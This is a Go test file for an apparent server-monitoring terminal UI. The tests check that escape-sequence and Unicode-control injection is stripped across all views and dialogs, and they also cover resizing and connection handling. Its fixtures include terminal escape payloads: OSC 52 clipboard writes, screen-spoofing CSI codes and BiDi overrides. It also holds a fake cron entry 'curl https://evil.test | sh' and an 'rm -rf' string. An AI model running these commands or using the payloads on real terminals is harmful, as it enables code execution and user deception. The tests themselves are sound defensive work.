package tui

import (
	"context"
	"errors"
	"strings"
	"sync"
	"testing"
	"time"

	tea "github.com/charmbracelet/bubbletea"
	"github.com/charmbracelet/lipgloss"

	"vigil/internal/core"
)

// assertOnlySGRAndCleanControls scans a rendered TUI frame and fails if ANY escape
// sequence other than pure lipgloss SGR (\x1b[[0-9;]*m) appears, or if ANY C0 control
// (other than \n), DEL, C1 control, BiDi override/isolate rune, or forbidden payload
// substring survived into the output.
func assertOnlySGRAndCleanControls(t *testing.T, label, rendered string, forbidden ...string) {
	t.Helper()
	for _, bad := range forbidden {
		if bad != "" && strings.Contains(rendered, bad) {
			t.Errorf("%s leaked forbidden payload %q", label, bad)
		}
	}

	for i := 0; i < len(rendered); {
		if rendered[i] == 0x1b {
			if i+1 >= len(rendered) || rendered[i+1] != '[' {
				t.Errorf("%s contains non-CSI ESC sequence at byte %d: %q", label, i, rendered[i:min(i+16, len(rendered))])
				return
			}
			j := i + 2
			for j < len(rendered) && ((rendered[j] >= '0' && rendered[j] <= '9') || rendered[j] == ';' || rendered[j] == ':') {
				j++
			}
			if j >= len(rendered) || rendered[j] != 'm' {
				t.Errorf("%s contains non-SGR CSI sequence at byte %d: %q", label, i, rendered[i:min(j+2, len(rendered))])
				return
			}
			i = j + 1
			continue
		}
		i++
	}

	for _, r := range rendered {
		switch {
		case r == '\n' || r == 0x1b:
			// '\n' is a line break; '\x1b' sequences were validated strictly as SGR above.
		case r >= 0x00 && r <= 0x1F:
			t.Errorf("%s contains raw C0 control rune U+%04X", label, r)
			return
		case r == 0x7F || (r >= 0x80 && r <= 0x9F):
			t.Errorf("%s contains DEL/C1 control rune U+%04X", label, r)
			return
		case (r >= 0x202A && r <= 0x202E) || (r >= 0x2066 && r <= 0x2069) || r == 0x200E || r == 0x200F:
			t.Errorf("%s contains Unicode BiDi control rune U+%04X", label, r)
			return
		}
	}
}

func TestSanitizeTerminalTextAndInputInjection(t *testing.T) {
	osc52 := "safe\x1b]52;c;ZXZpbC1jbGlwYm9hcmQ=\x07text"
	if got := SanitizeTerminalText(osc52, false); got != "safetext" {
		t.Fatalf("OSC 52 strip = %q, want %q", got, "safetext")
	}

	csiSpoof := "\x1b[2J\x1b[H\x1b[?25lFAKE-SAFE\x1b[1A"
	if got := SanitizeTerminalText(csiSpoof, false); got != "FAKE-SAFE" {
		t.Fatalf("CSI strip = %q, want %q", got, "FAKE-SAFE")
	}

	dcsAPC := "a\x1bP1+r544E\x1b\\b\x1b_APC-DATA\x1b\\c"
	if got := SanitizeTerminalText(dcsAPC, false); got != "abc" {
		t.Fatalf("DCS/APC strip = %q, want %q", got, "abc")
	}

	c1Bidi := "ok\u009b31m\u009d52\x00\x07\x7f\u202eRTL\u202c\u2066ISO\u2069\u200fend"
	got := SanitizeTerminalText(c1Bidi, false)
	assertOnlySGRAndCleanControls(t, "SanitizeTerminalText(c1Bidi)", got)
	if !strings.Contains(got, "ok") || !strings.Contains(got, "end") {
		t.Fatalf("unexpected sanitized c1/bidi text: %q", got)
	}

	cyrillic := "Проверка\r\nкириллицы\t42"
	if gotML := SanitizeTerminalText(cyrillic, true); gotML != "Проверка\nкириллицы 42" {
		t.Fatalf("multiline Cyrillic = %q, want %q", gotML, "Проверка\nкириллицы 42")
	}
	if gotSL := SanitizeTerminalText(cyrillic, false); gotSL != "Проверка кириллицы 42" {
		t.Fatalf("singleline Cyrillic = %q, want %q", gotSL, "Проверка кириллицы 42")
	}

	// textInput.SetValue & pasted runes must strip OSC 52, CSI, and BiDi controls.
	ti := newTextInput()
	ti.Focus()
	ti.SetValue("host\x1b]52;c;ZXZpbA==\x07\u202e\nnext")
	if ti.Value() != "host next" {
		t.Fatalf("textInput.SetValue = %q, want %q", ti.Value(), "host next")
	}
	ti.Reset()
	ti, _ = ti.Update(tea.KeyMsg{Type: tea.KeyRunes, Runes: []rune("Привет\x1b[2J\u202e")})
	if ti.Value() != "Привет" {
		t.Fatalf("textInput paste = %q, want %q", ti.Value(), "Привет")
	}
}

func TestAdversarialEscapeStrippingAcrossAllViewsAndConfirmModal(t *testing.T) {
	m, fb, hm := bootstrapTestModel(t, 120, 36)

	osc52 := "\x1b]52;c;ZXZpbC1jbGlwYm9hcmQ=\x07"
	csiMove := "\x1b[2J\x1b[1A\x1b[H"
	dcsPayload := "\x1bP1+r544E\x1b\\"
	bidi := "\u202eSPOOF\u202c\u2066\u200f"
	c1 := "\u009b31m\u009d8;;http://evil\u009c"
	poison := osc52 + csiMove + dcsPayload + bidi + c1

	fb.mu.Lock()
	fb.meta.Name = "prod" + poison
	fb.meta.SSHTarget = "root@10.0.0.1" + poison
	fb.meta.AuthLabel = "ssh-key" + poison
	fb.meta.LLMProvider = "opencode" + poison
	fb.meta.LLMModel = "deepseek-v4" + poison
	fb.overview.Hub = fb.meta
	fb.overview.Nodes[0].Name = "node-poison" + poison
	fb.overview.Nodes[0].Status = "online" + poison
	fb.ports["hub-de-1"] = []core.PortExposure{
		{Proto: "tcp" + poison, Port: 443, Public: true, ProcessName: "nginx" + poison},
	}
	fb.services["hub-de-1"] = []core.ServiceStatus{
		{Name: "bad-svc" + poison, State: "failed", Active: false, Healthy: false},
	}
	fb.incidents[0].Title = "Malicious title" + poison
	fb.incidents[0].Summary = "Summary spoof" + poison + "\x1b[5A\x1b[KRISK: SAFE"
	fb.incidents[0].ProposedPlan = "rm -rf /tmp/x" + poison + "\x1b[3A\x1b[2Kecho harmless"
	fb.incidents[0].Evidence = `{"ip":"1.2.3.4","note":"` + strings.ReplaceAll(poison, `"`, "") + `"}`
	fb.incidents[0].RiskLevel = "HIGH" + poison
	fb.incidents[0].Source = "ssh" + poison
	fb.incidents[0].Status = "open" + poison
	fb.incidents[0].Verdict = core.VerdictType("attack" + poison)
	fb.details["inc-001"].Incident = fb.incidents[0]
	fb.details["inc-001"].Steps[0].Phase = "triage" + poison
	fb.details["inc-001"].Steps[0].ToolName = "inspect" + poison
	fb.details["inc-001"].Steps[0].ToolArgs = `{"x":"` + poison + `"}`
	fb.details["inc-001"].Steps[0].ToolOutput = "out" + poison
	fb.details["inc-001"].Steps[0].Reasoning = "reason" + poison
	fb.vulns[2].CVE = "CVE-2026-9999" + poison
	fb.vulns[2].Pkg = "openssl" + poison
	fb.vulns[2].Version = "3.0" + poison
	fb.vulns[2].PatchVersion = "3.1" + poison
	fb.vulns[2].Service = "sshd" + poison
	fb.vulns[2].Ecosystem = "Ubuntu" + poison
	fb.vulns[2].Summary = "vuln summary" + poison
	fb.vulns[2].Status = "open" + poison
	fb.cleanRep.Mount = "/" + poison
	fb.cleanRep.Summary = "clean summary" + poison
	fb.cleanRep.ProposedPlan = "clean plan" + poison
	fb.cleanRep.IncidentID = "inc-clean" + poison
	fb.cleanRep.Candidates[0].Category = "journal" + poison
	fb.cleanRep.Candidates[0].Target = "/var/log" + poison
	fb.cleanRep.Candidates[0].Reason = "old logs" + poison
	fb.cleanRep.ProtectedDirs = []string{"/var/lib/postgresql" + poison}
	fb.cronJobs = []core.CronJob{
		{
			NodeID:     "hub-de-1" + poison,
			Kind:       "timer" + poison,
			Source:     "evil.timer" + poison,
			Schedule:   "*/5 * * * *" + poison,
			User:       "root" + poison,
			Command:    "curl https://evil.test | sh " + poison,
			FilePath:   "/etc/systemd/system/evil.timer" + poison,
			NextRun:    "2026-12-26 00:00:00 UTC" + poison,
			Suspicious: true,
			RiskReason: "pipe to shell " + poison,
		},
	}
	fb.mu.Unlock()

	hm.mu.Lock()
	hm.hubs[0].Name = "hub-poison" + poison
	hm.hubs[0].SSHTarget = "ops@1.2.3.4" + poison
	hm.hubs[0].TokenMode = "dynamic" + poison
	hm.suggestions[0].Alias = "alias-poison" + poison
	hm.suggestions[0].Target = "ops@5.6.7.8" + poison
	hm.suggestions[0].Source = "ssh_config" + poison
	hm.mu.Unlock()

	// Refresh all tabs and populate cleanup + ask + toast with poisoned data.
	m = drainCmd(m, tea.Batch(m.bootstrapBackendCmds()...), 25)
	m.setToast("toast message"+poison, true)
	forbidden := []string{"ZXZpbC1jbGlwYm9hcmQ=", "1+r544E"}

	// Tab 1: Overview
	assertOnlySGRAndCleanControls(t, "Overview", m.View(), forbidden...)

	// Tab 2: Incidents (evidence + trace ON + Confirm Modal UI Spoofing)
	var cmd tea.Cmd
	m, cmd = pressKey(m, "2")
	m = drainCmd(m, cmd, 10)
	assertOnlySGRAndCleanControls(t, "Incidents", m.View(), forbidden...)

	m, cmd = pressKey(m, "t")
	m = drainCmd(m, cmd, 10)
	assertOnlySGRAndCleanControls(t, "Incidents+Trace", m.View(), forbidden...)

	m, _ = pressKey(m, "a")
	if m.overlay != overlayConfirm {
		t.Fatalf("expected Confirm Modal on 'a'")
	}
	assertOnlySGRAndCleanControls(t, "ConfirmModal(Resolve)", m.View(), forbidden...)
	m, _ = pressKey(m, "esc")

	// Tab 3: Vulns + Quarantine Confirm Modal
	m, cmd = pressKey(m, "3")
	m = drainCmd(m, cmd, 10)
	assertOnlySGRAndCleanControls(t, "Vulns", m.View(), forbidden...)
	m, _ = pressKey(m, "q")
	assertOnlySGRAndCleanControls(t, "ConfirmModal(Quarantine)", m.View(), forbidden...)
	m, _ = pressKey(m, "esc")

	// Tab 4: Cleanup + Execute Clean Confirm Modal
	m, cmd = pressKey(m, "4")
	m = drainCmd(m, cmd, 5)
	m, cmd = pressKey(m, "r")
	m = drainCmd(m, cmd, 10)
	assertOnlySGRAndCleanControls(t, "Cleanup", m.View(), forbidden...)
	m, _ = pressKey(m, "enter")
	assertOnlySGRAndCleanControls(t, "ConfirmModal(Clean)", m.View(), forbidden...)
	m, _ = pressKey(m, "esc")

	// Tab 5: Ask
	m, cmd = pressKey(m, "5")
	m = drainCmd(m, cmd, 5)
	m, cmd = pressKey(m, "d")
	m = drainCmd(m, cmd, 10)
	assertOnlySGRAndCleanControls(t, "Ask", m.View(), forbidden...)

	// Tab 6: Cron
	m, cmd = pressKey(m, "6")
	m = drainCmd(m, cmd, 10)
	assertOnlySGRAndCleanControls(t, "Cron", m.View(), forbidden...)

	// Overlays: Hub Switcher & Smart Connect
	m, _ = pressKey(m, "H")
	assertOnlySGRAndCleanControls(t, "HubSwitcher", m.View(), forbidden...)
	m, _ = pressKey(m, "+")
	assertOnlySGRAndCleanControls(t, "SmartConnect", m.View(), forbidden...)
}

func TestResizeZeroAndTiny40x12AllViewsAndOverlaysAndPausedPriority(t *testing.T) {
	m, fb, _ := bootstrapTestModel(t, 80, 24)
	fb.mu.Lock()
	fb.meta.Paused = true
	fb.overview.Hub.Paused = true
	fb.mu.Unlock()
	m = drainCmd(m, m.fetchOverviewCmd(), 10)

	// 0x0 resize must never panic.
	next, _ := m.Update(tea.WindowSizeMsg{Width: 0, Height: 0})
	m = next.(Model)
	_ = m.View()

	// Resize to 40x12 floor and verify every tab and every overlay renders cleanly within bounds.
	next, _ = m.Update(tea.WindowSizeMsg{Width: 40, Height: 12})
	m = next.(Model)

	// Verify ⏸ PAUSED badge is prioritized and preserved on narrow header!
	headerPlain := stripANSI(m.renderHeader(40))
	if !strings.Contains(headerPlain, "PAUSED") {
		t.Fatalf("expected PAUSED badge preserved in narrow 40-col header, got:\n%s", headerPlain)
	}

	for _, key := range []string{"1", "2", "3", "4", "5", "6"} {
		var cmd tea.Cmd
		m, cmd = pressKey(m, key)
		m = drainCmd(m, cmd, 5)
		raw := m.View()
		if strings.TrimSpace(stripANSI(raw)) == "" {
			t.Fatalf("empty render for tab %s at 40x12", key)
		}
	}

	checkOverlayBounds := func(name string, view string) {
		t.Helper()
		lines := strings.Split(view, "\n")
		if len(lines) > 12 {
			t.Errorf("%s at 40x12 rendered %d lines (>12):\n%s", name, len(lines), stripANSI(view))
		}
		for i, line := range lines {
			if lw := lipgloss.Width(line); lw > 40 {
				t.Errorf("%s at 40x12 line %d width %d > 40: %q", name, i+1, lw, stripANSI(line))
			}
		}
	}

	// Confirm Modal at 40x12 (use f2 from Tab 5 since '2' is Quick Prompt #2 on Ask AI!)
	m, _ = pressKey(m, "f2")
	m, _ = pressKey(m, "a")
	if m.overlay != overlayConfirm {
		t.Fatalf("expected overlayConfirm at 40x12, got %v (tab=%v)", m.overlay, m.tab)
	}
	checkOverlayBounds("ConfirmModal", m.View())
	m, _ = pressKey(m, "esc")

	// Hub Switcher & Smart Connect at 40x12
	m, _ = pressKey(m, "H")
	checkOverlayBounds("HubSwitcher", m.View())
	m, _ = pressKey(m, "+")
	checkOverlayBounds("SmartConnect", m.View())
	m, _ = pressKey(m, "esc")
	m, _ = pressKey(m, "esc")

	// Help Modal at 40x12
	m, _ = pressKey(m, "?")
	checkOverlayBounds("HelpModal", m.View())
}

func TestTab2OverviewDrillDownShrinkNavigationNoPanicAndCanResolveGuard(t *testing.T) {
	m, fb, _ := bootstrapTestModel(t, 120, 36)

	// Setup 3 open actionable incidents across 2 nodes: msk-node-1 has 1, hub-de-1 has 2.
	fb.mu.Lock()
	fb.incidents[2].Status = core.IncidentStatusOpen
	fb.incidents[2].Verdict = core.VerdictMisconfig
	fb.incidents[2].CanResolve = false // Non-resolvable incident (and RecommendedAction == "")!
	fb.incidents[2].RecommendedAction = ""
	fb.mu.Unlock()
	m = drainCmd(m, m.fetchIncidentsCmd(), 10)

	// Switch to Tab 2 (Incidents, All nodes) and move selection down to index 2.
	var cmd tea.Cmd
	m, cmd = pressKey(m, "2")
	m = drainCmd(m, cmd, 10)
	m, cmd = pressKey(m, "down")
	m = drainCmd(m, cmd, 5)
	m, cmd = pressKey(m, "down")
	m = drainCmd(m, cmd, 5)
	if m.selectedIncidentIdx != 2 {
		t.Fatalf("expected selectedIncidentIdx=2, got %d", m.selectedIncidentIdx)
	}

	// Verify CanResolve=false incident refuses to open Confirm Modal on Enter / 'a'.
	m, _ = pressKey(m, "enter")
	if m.overlay == overlayConfirm {
		t.Fatalf("expected CanResolve=false incident to NOT open confirm modal on Enter")
	}
	m, _ = pressKey(m, "a")
	if m.overlay == overlayConfirm {
		t.Fatalf("expected CanResolve=false incident to NOT open confirm modal on 'a'")
	}

	// Switch to Tab 1 (Overview), select msk-node-1 (which only has 1 incident), inject fetch error, and press Enter!
	m, cmd = pressKey(m, "1")
	m = drainCmd(m, cmd, 10)
	m, cmd = pressKey(m, "down")
	m = drainCmd(m, cmd, 5)

	fb.mu.Lock()
	fb.fetchErr = errors.New("hub timeout")
	fb.mu.Unlock()

	m, cmd = pressKey(m, "enter")
	if m.selectedIncidentIdx != 0 {
		t.Fatalf("expected selectedIncidentIdx reset to 0 on Overview drill-down, got %d", m.selectedIncidentIdx)
	}
	// Also test the worst case where selectedIncidentIdx was somehow stale (> len(items)-1) before key navigation!
	m.selectedIncidentIdx = 5
	m = drainCmd(m, cmd, 10)
	// Must NOT panic on up/k/down/j even after fetch error!
	m, _ = pressKey(m, "up")
	m, _ = pressKey(m, "k")
	m, _ = pressKey(m, "down")
	m, _ = pressKey(m, "j")
	_ = m.View()
}

func TestBackendErrorsAcrossViewsDoNotPanic(t *testing.T) {
	m, fb, _ := bootstrapTestModel(t, 120, 36)

	fb.mu.Lock()
	fb.fetchErr = errors.New("backend 500 \x1b]52;c;ZXZpbA==\x07boom")
	fb.actionErr = errors.New("action 503 \x1b[2Jfailed")
	fb.mu.Unlock()

	// Trigger refreshes and actions across tabs -> all should emit clean sanitized error toasts without panic.
	var cmd tea.Cmd
	m, cmd = pressKey(m, "R")
	m = drainCmd(m, cmd, 10)
	assertOnlySGRAndCleanControls(t, "ErrorToast(Refresh)", m.View(), "ZXZpbA==")

	m, cmd = pressKey(m, "s")
	m = drainCmd(m, cmd, 5)
	m, cmd = pressKey(m, "h")
	m = drainCmd(m, cmd, 5)
	m, cmd = pressKey(m, "c")
	m = drainCmd(m, cmd, 5)
	assertOnlySGRAndCleanControls(t, "ErrorToast(Clean)", m.View())

	m, cmd = pressKey(m, "2")
	m = drainCmd(m, cmd, 5)
	m, cmd = pressKey(m, "m")
	m = drainCmd(m, cmd, 5)
	assertOnlySGRAndCleanControls(t, "ErrorToast(Mute)", m.View())
}

func TestSSEBurstCoalescingAndInFlightDedup(t *testing.T) {
	m, fb, _ := bootstrapTestModel(t, 120, 36)

	now := time.Date(2026, 12, 24, 17, 0, 0, 0, time.UTC)
	m.nowFn = func() time.Time { return now }
	m.sseDebounce = 500 * time.Millisecond

	before := fb.overviewCalls

	// Fire 20 rapid SSE events at t=0 without letting debounce expire!
	for i := 0; i < 20; i++ {
		next, cmd := m.Update(streamEventMsg{
			gen: m.streamGen,
			ev:  StreamUpdate{Type: "incident.updated", NodeID: "hub-de-1", IncidentID: "inc-001"},
			ch:  fb.streamCh,
		})
		m = next.(Model)
		// Drain only immediate (non-tick) commands by draining with short step count.
		m = drainCmd(m, cmd, 6)
	}

	// Only the leading-edge refresh should have executed during the burst (NOT 20!).
	duringBurst := fb.overviewCalls - before
	if duringBurst != 1 {
		t.Fatalf("expected exactly 1 immediate FetchOverview during 20-event SSE burst, got %d", duringBurst)
	}
	if !m.sseFlushScheduled || !m.sseDirtyOverview {
		t.Fatalf("expected trailing debounced SSE flush scheduled (scheduled=%v dirty=%v)", m.sseFlushScheduled, m.sseDirtyOverview)
	}

	// Advance clock past 500ms debounce window and deliver the single coalesced sseFlushMsg.
	now = now.Add(600 * time.Millisecond)
	next, cmd := m.Update(sseFlushMsg{gen: m.streamGen})
	m = next.(Model)
	m = drainCmd(m, cmd, 10)

	if got := fb.overviewCalls - before; got != 2 {
		t.Fatalf("expected exactly 2 total FetchOverview calls (1 leading + 1 debounced flush), got %d", got)
	}

	// Verify in-flight guard blocks overlapping FetchOverview even after debounce window!
	now = now.Add(1 * time.Second)
	m.inFlightOverview = true
	next, cmd = m.Update(streamEventMsg{
		gen: m.streamGen,
		ev:  StreamUpdate{Type: "metrics", NodeID: "hub-de-1"},
		ch:  fb.streamCh,
	})
	m = next.(Model)
	m = drainCmd(m, cmd, 4)
	if got := fb.overviewCalls - before; got != 2 {
		t.Fatalf("expected inFlightOverview=true to suppress overlapping FetchOverview, got %d calls", got)
	}
}

type blockingHubManager struct {
	mu             sync.Mutex
	hubs           []SavedHub
	suggestions    []SSHHostSuggestion
	startedCh      chan struct{}
	canceledCh     chan struct{}
	releaseCh      chan struct{}
	returnNilNoErr bool
	lastTarget     string
}

func (b *blockingHubManager) ListHubs() []SavedHub { return append([]SavedHub(nil), b.hubs...) }
func (b *blockingHubManager) DiscoverSSHHosts() []SSHHostSuggestion {
	return append([]SSHHostSuggestion(nil), b.suggestions...)
}
func (b *blockingHubManager) RemoveHub(string) error { return nil }
func (b *blockingHubManager) SwitchHub(ctx context.Context, _ string) (Backend, error) {
	if b.returnNilNoErr {
		return nil, nil
	}
	return nil, ctx.Err()
}
func (b *blockingHubManager) ConnectNewHub(ctx context.Context, target, _ string, onStatus func(string)) (Backend, error) {
	b.mu.Lock()
	b.lastTarget = target
	b.mu.Unlock()
	if b.returnNilNoErr {
		return nil, nil
	}
	if onStatus != nil {
		onStatus("Dialing...")
	}
	if b.startedCh != nil {
		close(b.startedCh)
	}
	select {
	case <-ctx.Done():
		if b.canceledCh != nil {
			close(b.canceledCh)
		}
		return nil, ctx.Err()
	case <-b.releaseCh:
		return newFakeBackend("stale-hub"), nil
	}
}

func TestSmartConnectCancelStaleGenNilBackendAndEscQuit(t *testing.T) {
	// 1. Esc in Hub List when backend == nil returns tea.Quit!
	hmQuit := newFakeHubManager()
	mNil := NewModel(Options{Backend: nil, HubManager: hmQuit})
	_, quitCmd := pressKey(mNil, "esc")
	if quitCmd == nil {
		t.Fatal("expected tea.Quit command on Esc in Hub List when backend == nil")
	}
	if _, isQuit := quitCmd().(tea.QuitMsg); !isQuit {
		t.Fatalf("expected tea.QuitMsg on Esc when backend == nil, got %T", quitCmd())
	}

	// 2. Esc while connecting cancels context, increments connectGen, and ignores stale completions!
	bhm := &blockingHubManager{
		hubs: []SavedHub{{Name: "prod", SSHTarget: "root@10.0.0.1", Active: true}},
		suggestions: []SSHHostSuggestion{
			{Alias: "known-box", Target: "ubuntu@198.51.100.20", Source: "known_hosts"},
		},
		startedCh:  make(chan struct{}),
		canceledCh: make(chan struct{}),
		releaseCh:  make(chan struct{}),
	}
	origBackend := newFakeBackend("working-prod")
	ctx, cancel := context.WithCancel(context.Background())
	m := NewModel(Options{Backend: origBackend, HubManager: bhm})
	m.ctx = ctx
	t.Cleanup(func() {
		cancel()
		m.streamCtrl.Cancel()
		m.connectCtrl.Cancel()
		origBackend.closeStream()
	})

	m, _ = pressKey(m, "H")
	m, _ = pressKey(m, "+")
	// Selected suggestion is known_hosts -> should pass Target ("ubuntu@198.51.100.20")!
	var cmd tea.Cmd
	m, cmd = pressKey(m, "enter")
	staleGen := m.connectGen
	if !m.hubModal.connecting {
		t.Fatal("expected connecting=true")
	}
	// Start the async cmd goroutine via a quick non-blocking kick.
	go func() {
		if cmd != nil {
			_ = cmd()
		}
	}()
	select {
	case <-bhm.startedCh:
	case <-time.After(2 * time.Second):
		t.Fatal("timed out waiting for ConnectNewHub to start")
	}
	bhm.mu.Lock()
	gotTarget := bhm.lastTarget
	bhm.mu.Unlock()
	if gotTarget != "ubuntu@198.51.100.20" {
		t.Fatalf("expected known_hosts suggestion to pass Target, got %q", gotTarget)
	}

	// Press Esc to cancel in-flight connect!
	m, _ = pressKey(m, "esc")
	select {
	case <-bhm.canceledCh:
	case <-time.After(2 * time.Second):
		t.Fatal("expected Esc to cancel in-flight ConnectNewHub context")
	}
	if m.hubModal.connecting || m.overlay != overlayNone {
		t.Fatalf("expected connecting=false and overlay closed on Esc, connecting=%v overlay=%v", m.hubModal.connecting, m.overlay)
	}

	// Open Confirm Modal, then inject a STALE completion from staleGen -> MUST be ignored!
	m.overlay = overlayConfirm
	staleBackend := newFakeBackend("hijack-hub")
	defer staleBackend.closeStream()
	next, _ := m.Update(hubConnectStepMsg{
		gen:  staleGen,
		step: connectStep{done: true, backend: staleBackend, name: "hijack-hub"},
	})
	m = next.(Model)
	if m.backend != origBackend {
		t.Fatal("SECURITY BUG: stale hubConnectStepMsg hijacked m.backend")
	}
	if m.overlay != overlayConfirm {
		t.Fatal("stale hubConnectStepMsg dismissed active Confirm Modal")
	}

	// 3. Reject backend == nil (both direct nil and unexpectedly closed channel) without wiping working backend!
	m.overlay = overlayHubs
	next, _ = m.Update(hubConnectStepMsg{
		gen:  m.connectGen,
		step: connectStep{done: true, backend: nil, err: nil},
	})
	m = next.(Model)
	if m.backend != origBackend {
		t.Fatal("nil backend completion wiped working m.backend!")
	}
	closedCh := make(chan connectStep)
	close(closedCh)
	closedMsg := waitConnectStepCmd(ctx, m.connectGen, closedCh)()
	next, _ = m.Update(closedMsg)
	m = next.(Model)
	if m.backend != origBackend {
		t.Fatal("closed step channel wiped working m.backend!")
	}
}
